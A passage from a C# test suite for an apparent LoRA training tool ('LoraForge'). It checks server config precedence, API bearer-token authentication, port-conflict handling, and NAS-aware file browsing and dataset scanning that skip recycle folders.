        string? origKey = Environment.GetEnvironmentVariable("LORAFORGE_API_KEY");
        try
        {
            Environment.SetEnvironmentVariable("LORAFORGE_HOST", null);
            Environment.SetEnvironmentVariable("LORAFORGE_PORT", null);
            Environment.SetEnvironmentVariable("LORAFORGE_API_KEY", null);

            var fromFile = ServerConfigStore.ResolveEffective(configPath: cfgPath);
            Assert(fromFile.Host == "100.64.12.34" && fromFile.Port == 8865 && fromFile.ApiKey == key1,
                $"Expected server.json values when env/CLI unset, got {fromFile}");

            Environment.SetEnvironmentVariable("LORAFORGE_HOST", "192.168.1.77");
            Environment.SetEnvironmentVariable("LORAFORGE_PORT", "9123");
            Environment.SetEnvironmentVariable("LORAFORGE_API_KEY", "env-token-xyz");
            var fromEnv = ServerConfigStore.ResolveEffective(configPath: cfgPath);
            Assert(fromEnv.Host == "192.168.1.77" && fromEnv.Port == 9123 && fromEnv.ApiKey == "env-token-xyz",
                $"Expected env vars to override server.json, got {fromEnv}");

            var fromCli = ServerConfigStore.ResolveEffective(
                cliHost: "0.0.0.0",
                cliPort: 9876,
                cliApiKey: "cli-token-abc",
                configPath: cfgPath);
            Assert(fromCli.Host == "0.0.0.0" && fromCli.Port == 9876 && fromCli.ApiKey == "cli-token-abc",
                $"Expected CLI args to override env & server.json, got {fromCli}");
        }
        finally
        {
            Environment.SetEnvironmentVariable("LORAFORGE_HOST", origHost);
            Environment.SetEnvironmentVariable("LORAFORGE_PORT", origPort);
            Environment.SetEnvironmentVariable("LORAFORGE_API_KEY", origKey);
        }

        // 5. Interface enumeration always exposes 127.0.0.1 and 0.0.0.0
        var addrs = ServerConfigStore.EnumerateBindableAddresses();
        Assert(addrs.Any(a => a.Address == "127.0.0.1" && a.Category == "Loopback"), "Expected 127.0.0.1 in EnumerateBindableAddresses");
        Assert(addrs.Any(a => a.Address == "0.0.0.0" && a.Category == "All"), "Expected 0.0.0.0 in EnumerateBindableAddresses");

        // 6. Live non-admin TcpListener binding on 0.0.0.0 (zero Windows URLACL required!) + /api/health metadata
        using var server = new LoraForgeApiServer(new LoraForgeApiServerOptions
        {
            Host = "0.0.0.0",
            Port = 0, // atomic ephemeral port
            ApiKey = key1
        });
        server.Start();
        try
        {
            Assert(server.IsRunning && server.BindHost == "0.0.0.0" && server.BoundPort > 0, "Expected running 0.0.0.0 server with ephemeral BoundPort");
            Assert(server.GetReachableUrls().Count >= 1, "Expected at least one reachable URL");

            using var http = new HttpClient { BaseAddress = new Uri($"http://127.0.0.1:{server.BoundPort}"), Timeout = TimeSpan.FromSeconds(15) };
            using (var hDoc = JsonDocument.Parse(await http.GetStringAsync("/api/health")))
            {
                Assert(hDoc.RootElement.GetProperty("bind_host").GetString() == "0.0.0.0", "Expected bind_host=0.0.0.0 in /api/health");
                Assert(hDoc.RootElement.GetProperty("bind_port").GetInt32() == server.BoundPort, "Expected matching bind_port in /api/health");
                Assert(hDoc.RootElement.GetProperty("reachable_urls").GetArrayLength() >= 1, "Expected reachable_urls array in /api/health");
            }

            // Auth required on non-loopback bind
            var unauth = await http.GetAsync("/api/jobs");
            Assert(unauth.StatusCode == HttpStatusCode.Unauthorized, $"Expected 401 without Bearer token, got {unauth.StatusCode}");
            http.DefaultRequestHeaders.Authorization = new AuthenticationHeaderValue("Bearer", key1);
            var authOk = await http.GetAsync("/api/jobs");
            Assert(authOk.StatusCode == HttpStatusCode.OK, $"Expected 200 with Bearer token, got {authOk.StatusCode}");

            // 7. Starting a second server on the exact same occupied IP & port fails with a clear port-in-use message
            bool caughtConflict = false;
            try
            {
                using var conflictSrv = new LoraForgeApiServer(new LoraForgeApiServerOptions
                {
                    Host = "0.0.0.0",
                    Port = server.BoundPort,
                    ApiKey = key1
                });
                conflictSrv.Start();
            }
            catch (InvalidOperationException ex) when (ex.Message.Contains("already in use", StringComparison.OrdinalIgnoreCase))
            {
                caughtConflict = true;
            }
            Assert(caughtConflict, "Starting a second server on an occupied port must throw a clear 'already in use' InvalidOperationException");
        }
        finally
        {
            await server.StopAsync();
        }
    }

    private static async Task TestNetworkStorageBrowserAndNasResilienceAsync(string tempRoot)
    {
        // 1. Assembly version check >= 0.4.2
        Version? asmVer = typeof(StorageBrowser).Assembly.GetName().Version;
        Assert(asmVer is not null && asmVer >= new Version(0, 4, 2, 0), $"Expected LoraForge.Core assembly version >= 0.4.2, got {asmVer}");

        // 2. Network path classification (UNC backslash + forward slash vs local path)
        Assert(StorageBrowser.IsNetworkPath(@"\\nas-box\datasets\lora_v1"), "Expected Windows SMB UNC backslash path to be detected as network path");
        Assert(StorageBrowser.IsNetworkPath("//192.168.1.50/media/clips"), "Expected SMB UNC forward-slash path to be detected as network path");
        Assert(!StorageBrowser.IsNetworkPath(tempRoot), "Expected local temp directory to be classified as non-network");

        // 3. Cross-platform storage root discovery
        var roots = StorageBrowser.ListRoots();
        Assert(roots.Count >= 1 && roots.Any(r => r.IsReady), "Expected StorageBrowser.ListRoots() to return at least one ready root");

        // 4. NAS junk/recycle folder exclusion in StorageBrowser, DatasetScanner, and CaptionCurator
        string nasSim = Path.Combine(tempRoot, "nas_sim_v042");
        string validSub = Path.Combine(nasSim, "valid_sub");
        string recycleDir = Path.Combine(nasSim, "#recycle");
        string synoDir = Path.Combine(nasSim, "@eaDir");
        string trashDir = Path.Combine(nasSim, ".Trash-1000");
        Directory.CreateDirectory(validSub);
        Directory.CreateDirectory(recycleDir);
        Directory.CreateDirectory(synoDir);
        Directory.CreateDirectory(trashDir);

        File.WriteAllBytes(Path.Combine(validSub, "clean.png"), MakeFakePng(512, 512, payloadSalt: 11));
        File.WriteAllText(Path.Combine(validSub, "clean.txt"), "concept_style, clean portrait");
        File.WriteAllBytes(Path.Combine(recycleDir, "deleted.png"), MakeFakePng(512, 512, payloadSalt: 22));
        File.WriteAllText(Path.Combine(recycleDir, "deleted.txt"), "deleted_recycle_garbage");
        File.WriteAllBytes(Path.Combine(synoDir, "thumb.png"), MakeFakePng(512, 512, payloadSalt: 33));
        File.WriteAllBytes(Path.Combine(trashDir, "trashed.png"), MakeFakePng(512, 512, payloadSalt: 44));
        WriteMockSafeTensors(Path.Combine(nasSim, "adapter.safetensors"), "{\"__metadata__\":{\"ss_network_dim\":\"16\"}}", 32);
        File.WriteAllText(Path.Combine(nasSim, "notes.txt"), "plain text file");

        var dirsOnly = StorageBrowser.Browse(nasSim, "dirs");
        Assert(dirsOnly.Entries.Count == 1 && dirsOnly.Entries[0].Name == "valid_sub" && dirsOnly.Entries[0].IsDirectory,
            $"Expected only valid_sub in dirs mode (skipping #recycle/@eaDir/.Trash-1000 and files), got: {string.Join(", ", dirsOnly.Entries.Select(e => e.Name))}");

        var stBrowse = StorageBrowser.Browse(nasSim, "safetensors");
        Assert(stBrowse.Entries.Any(e => e.IsDirectory && e.Name == "valid_sub"), "Expected valid_sub in safetensors mode");
        Assert(stBrowse.Entries.Any(e => !e.IsDirectory && e.Name == "adapter.safetensors"), "Expected adapter.safetensors in safetensors mode");
        Assert(!stBrowse.Entries.Any(e => e.Name == "notes.txt"), "Expected notes.txt filtered out in safetensors mode");
        Assert(!stBrowse.Entries.Any(e => e.Name is "#recycle" or "@eaDir" or ".Trash-1000"), "Expected NAS recycle/meta folders excluded");

        // Passing a file path to Browse resolves to its parent directory
        var fromFile = StorageBrowser.Browse(Path.Combine(nasSim, "adapter.safetensors"), "safetensors");
        Assert(string.Equals(Path.GetFullPath(fromFile.CurrentPath).TrimEnd(Path.DirectorySeparatorChar), Path.GetFullPath(nasSim).TrimEnd(Path.DirectorySeparatorChar), StringComparison.OrdinalIgnoreCase),
            "Expected browsing a file path to resolve cleanly to its parent directory");

        // DatasetScanner skips #recycle, @eaDir, .Trash-1000 completely
        var scan = DatasetScanner.Scan(nasSim, new DatasetScanOptions
        {
            TargetResolution = 512,
            MinShortSide = 256,
            ComputeContentHashes = true,
            UsePersistentIndex = false
        });
        Assert(scan.StaticImageCount == 1 && scan.CuratedCleanCount == 1,
            $"Expected 1 static clean image after skipping NAS recycle/meta folders, got static={scan.StaticImageCount}, clean={scan.CuratedCleanCount}");
        Assert(!scan.Entries.Any(e => e.RelativePath.Contains("#recycle", StringComparison.OrdinalIgnoreCase)
                                   || e.RelativePath.Contains("@eaDir", StringComparison.OrdinalIgnoreCase)
                                   || e.RelativePath.Contains(".Trash-", StringComparison.OrdinalIgnoreCase)),
            "Expected zero entries from #recycle, @eaDir, or .Trash-* in DatasetScanner output");

        // CaptionCurator skips #recycle/deleted.txt
        var capStats = CaptionCurator.Analyze(nasSim);
        Assert(!capStats.TopTags.Any(t => t.Tag.Contains("deleted_recycle_garbage", StringComparison.OrdinalIgnoreCase)),
            "Expected CaptionCurator to ignore caption files inside #recycle");

        // 5. Authenticated /api/fs/roots & /api/fs/browse + embedded Web UI modal check
        const string apiKey = "fs-browser-secret-v042";
        using var server = new LoraForgeApiServer(new LoraForgeApiServerOptions
        {
            Host = "127.0.0.1",
            Port = 0,
            ApiKey = apiKey
        });
        server.Start();
        try
        {
            using var http = new HttpClient { BaseAddress = new Uri($"http://127.0.0.1:{server.BoundPort}"), Timeout = TimeSpan.FromSeconds(15) };

            string uiHtml = await http.GetStringAsync("/");
            Assert(uiHtml.Contains("id=\"fsModal\"", StringComparison.Ordinal)
                && uiHtml.Contains("/api/fs/roots", StringComparison.Ordinal)
                && uiHtml.Contains("/api/fs/browse", StringComparison.Ordinal),
                "Expected embedded Web UI HTML to include #fsModal and /api/fs/* endpoints");

            // Unauthenticated /api/fs/* MUST return 401
            var unauthRoots = await http.GetAsync("/api/fs/roots");
            Assert(unauthRoots.StatusCode == HttpStatusCode.Unauthorized, $"Expected 401 on GET /api/fs/roots without auth, got {unauthRoots.StatusCode}");
            var unauthBrowse = await http.PostAsync("/api/fs/browse", new StringContent(JsonSerializer.Serialize(new { path = nasSim, mode = "dirs" }), Encoding.UTF8, "application/json"));
            Assert(unauthBrowse.StatusCode == HttpStatusCode.Unauthorized, $"Expected 401 on POST /api/fs/browse without auth, got {unauthBrowse.StatusCode}");

            // Authenticated requests succeed
            http.DefaultRequestHeaders.Authorization = new AuthenticationHeaderValue("Bearer", apiKey);
            using (var rDoc = JsonDocument.Parse(await http.GetStringAsync("/api/fs/roots")))
            {
                Assert(rDoc.RootElement.GetProperty("roots").GetArrayLength() >= 1, "Expected non-empty roots array from /api/fs/roots");
            }

            var browseResp = await http.PostAsync("/api/fs/browse",
                new StringContent(JsonSerializer.Serialize(new { path = nasSim, mode = "safetensors" }), Encoding.UTF8, "application/json"));
            Assert(browseResp.StatusCode == HttpStatusCode.OK, $"Expected 200 on POST /api/fs/browse, got {browseResp.StatusCode}");
            using (var bDoc = JsonDocument.Parse(await browseResp.Content.ReadAsStringAsync()))
            {
                var names = bDoc.RootElement.GetProperty("entries").EnumerateArray().Select(e => e.GetProperty("name").GetString()).ToList();
                Assert(names.Contains("valid_sub") && names.Contains("adapter.safetensors") && !names.Contains("#recycle") && !names.Contains("notes.txt"),
                    $"Unexpected /api/fs/browse entries: {string.Join(", ", names)}");
            }
        }
        finally
        {
            await server.StopAsync();
        }
    }

    private static void WriteGradientBmp(string path, int w, int h, bool invert)
    {
        int stride = ((w * 3 + 3) / 4) * 4;
        int pixelBytes = stride * h;
        byte[] buf = new byte[54 + pixelBytes];
        buf[0] = (byte)'B';
        buf[1] = (byte)'M';
        BinaryPrimitives.WriteInt32LittleEndian(buf.AsSpan(2, 4), buf.Length);
        BinaryPrimitives.WriteInt32LittleEndian(buf.AsSpan(10, 4), 54);
        BinaryPrimitives.WriteInt32LittleEndian(buf.AsSpan(14, 4), 40);
        BinaryPrimitives.WriteInt32LittleEndian(buf.AsSpan(18, 4), w);
        BinaryPrimitives.WriteInt32LittleEndian(buf.AsSpan(22, 4), h);
        BinaryPrimitives.WriteUInt16LittleEndian(buf.AsSpan(26, 2), 1);
        BinaryPrimitives.WriteUInt16LittleEndian(buf.AsSpan(28, 2), 24);
        BinaryPrimitives.WriteInt32LittleEndian(buf.AsSpan(34, 4), pixelBytes);

        for (int y = 0; y < h; y++)
        {
            int rowOff = 54 + y * stride;
            for (int x = 0; x < w; x++)
            {
                double nx = (double)x / Math.Max(1, w - 1);
                double ny = (double)y / Math.Max(1, h - 1);
                double val = 0.65 * nx + 0.35 * (ny * ny);
                if (invert) val = 1.0 - val;
                byte lum = (byte)Math.Clamp((int)(val * 255.0), 0, 255);
                buf[rowOff + x * 3] = lum;
                buf[rowOff + x * 3 + 1] = lum;
                buf[rowOff + x * 3 + 2] = lum;
            }
        }
        File.WriteAllBytes(path, buf);
    }

    private static void WriteMockSafeTensors(string path, string headerJson, int payloadBytes)
    {
        byte[] jsonBytes = Encoding.UTF8.GetBytes(headerJson);
        byte[] lenPrefix = new byte[8];
        BinaryPrimitives.WriteUInt64LittleEndian(lenPrefix, (ulong)jsonBytes.Length);
        using var fs = File.Create(path);
        fs.Write(lenPrefix);
        fs.Write(jsonBytes);
        fs.Write(new byte[payloadBytes]);
    }

    private sealed class MockVisionHandler(Func<HttpRequestMessage, string> responder) : HttpMessageHandler
    {
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken cancellationToken)
        {
            string json = responder(request);
            return Task.FromResult(new HttpResponseMessage(HttpStatusCode.OK)
            {
                Content = new StringContent(json, Encoding.UTF8, "application/json")
            });
        }
    }

    private sealed class StatusCodeMockHandler(HttpStatusCode code, string body, Action onCall) : HttpMessageHandler
    {
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken cancellationToken)
        {
            onCall();
            return Task.FromResult(new HttpResponseMessage(code)
            {
                Content = new StringContent(body, Encoding.UTF8, "application/json")
            });
        }
    }
}
